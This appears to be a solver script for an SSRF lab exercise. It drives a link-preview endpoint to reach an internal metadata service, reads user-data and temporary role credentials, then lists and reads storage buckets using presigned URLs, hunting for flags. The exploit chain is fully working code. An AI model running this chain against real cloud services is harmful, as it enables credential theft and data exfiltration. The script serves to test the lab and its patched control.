"""Solver for skyforge-ssrf (lab-format §6). Runs in the iav-solver image on the instance network —
never from the host (Principle 6). Talks only to the host in IAV_TARGETS (`web`); metadata and storage
aren't exposed, so every request to them is made by the lab's own link preview (the SSRF).

Vulnerable variant: user-data on the metadata service (flag `metadata`) names the storage endpoint and
buckets; the public bucket is listed anonymously (flag `public-bucket`); the role's temporary credentials
from the metadata service sign presigned URLs for the private bucket (flag `private-object`). Exit 0.
Patched control: the preview refuses internal targets, so nothing is reached, no flag is printed (exit 1) —
which is the control's PASS.
"""

import hashlib
import hmac
import json
import os
import re
import sys
import time
from urllib.parse import urlencode

import requests

FLAG_RE = re.compile(r"IAV\{[0-9a-f]{32}\}")
MAX_OBJECTS = 25  # bounded: the lab's buckets hold a handful of objects
# Used only if discovery fails (the help page and user-data name these).
FALLBACK = {"metadata": "http://metadata.skyforge.internal", "storage": "http://storage.skyforge.internal",
            "assets": "public-assets", "backups": "skyforge-backups"}


class Deadline(Exception):
    pass


def check_deadline() -> None:
    deadline = float(os.environ.get("IAV_DEADLINE") or 0)
    if deadline and time.time() > deadline:
        raise Deadline()


class Previewer:
    """Makes the lab's link preview fetch URLs for us."""

    def __init__(self, web: str, notes: list[str]):
        self.web, self.notes, self.s = web, notes, requests.Session()

    def get(self, url: str) -> tuple[int, str] | None:
        check_deadline()
        r = self.s.post(f"{self.web}/preview", json={"url": url}, timeout=20)
        if r.status_code != 200:
            shown = url.split("?", 1)[0]
            self.notes.append(f"preview refused {shown}: HTTP {r.status_code} {r.text[:120].strip()}")
            return None
        card = r.json()
        return card.get("status", 0), card.get("text", "")


def presign(storage: str, path: str, creds: dict) -> str:
    expires = str(int(time.time()) + 600)
    sig = hmac.new(creds["SecretAccessKey"].encode(), f"GET\n{path}\n{expires}".encode(), hashlib.sha256).hexdigest()
    query = urlencode({"X-Sky-Credential": creds["AccessKeyId"], "X-Sky-Security-Token": creds["Token"],
                       "X-Sky-Expires": expires, "X-Sky-Signature": sig})
    return f"{storage}{path}?{query}"


def loot_bucket(p: Previewer, storage: str, bucket: str, creds: dict | None) -> str | None:
    """List a bucket through the preview (signed if creds are given) and read objects until a flag shows up."""
    url = (lambda path: presign(storage, path, creds)) if creds else (lambda path: storage + path)
    listing = p.get(url(f"/{bucket}/"))
    if not listing or listing[0] != 200:
        p.notes.append(f"bucket {bucket}: not listable ({listing[0] if listing else 'refused'})")
        return None
    keys = re.findall(r"<Key>([^<]+)</Key>", listing[1])[:MAX_OBJECTS]
    p.notes.append(f"bucket {bucket}: {len(keys)} keys")
    for key in keys:
        got = p.get(url(f"/{bucket}/{key}"))
        m = FLAG_RE.search(got[1]) if got and got[0] == 200 else None
        if m:
            p.notes.append(f"flag in {bucket}/{key}")
            return m.group(0)
    return None


def main() -> int:
    try:
        web = json.loads(os.environ["IAV_TARGETS"])["web"]["url"].rstrip("/")
    except (KeyError, ValueError, TypeError) as exc:
        print(f"bad IAV_TARGETS: {exc}", file=sys.stderr)
        return 2
    flags: dict[str, str] = {}
    notes: list[str] = []
    p = Previewer(web, notes)
    try:
        help_page = requests.get(f"{web}/help", timeout=10).text
        m = re.search(r"http://metadata\.[a-z0-9.-]+", help_page)
        metadata = m.group(0) if m else FALLBACK["metadata"]
        notes.append(f"metadata endpoint from the help page: {metadata}")

        # 1. SSRF -> metadata user-data (flag `metadata`), which names the storage endpoint and buckets.
        ud = p.get(f"{metadata}/latest/user-data")
        ud_text = ud[1] if ud else ""
        if ud and (m := FLAG_RE.search(ud_text)):
            flags["metadata"] = m.group(0)
        conf = dict(re.findall(r"^\s*(SKY_[A-Z_]+)=(\S+)", ud_text, re.M))
        storage = conf.get("SKY_STORAGE_ENDPOINT", FALLBACK["storage"]).rstrip("/")

        # 2. SSRF -> storage: the public bucket lists and reads anonymously (flag `public-bucket`).
        if found := loot_bucket(p, storage, conf.get("SKY_ASSET_BUCKET", FALLBACK["assets"]), None):
            flags["public-bucket"] = found

        # 3. SSRF -> metadata credentials -> presigned URLs for the private bucket (flag `private-object`).
        roles = p.get(f"{metadata}/latest/meta-data/iam/security-credentials/")
        creds = None
        if roles and roles[0] == 200 and roles[1].split():
            got = p.get(f"{metadata}/latest/meta-data/iam/security-credentials/{roles[1].split()[0]}")
            if got and got[0] == 200:
                creds = json.loads(got[1])
                notes.append(f"temporary credentials for {roles[1].split()[0]}: {creds.get('AccessKeyId')}")
        if creds:
            if found := loot_bucket(p, storage, conf.get("SKY_BACKUP_BUCKET", FALLBACK["backups"]), creds):
                flags["private-object"] = found
    except Deadline:
        print("deadline reached", file=sys.stderr)
        print(json.dumps({"schema": "iav.solve.v1", "flags": flags, "checks": {}, "notes": notes}))
        return 3
    except (requests.RequestException, ValueError, KeyError) as exc:
        print(f"solver error: {exc!r}", file=sys.stderr)
        return 2
    print(json.dumps({"schema": "iav.solve.v1", "flags": flags, "checks": {}, "notes": notes}))
    return 0 if len(flags) == 3 else 1


if __name__ == "__main__":
    sys.exit(main())
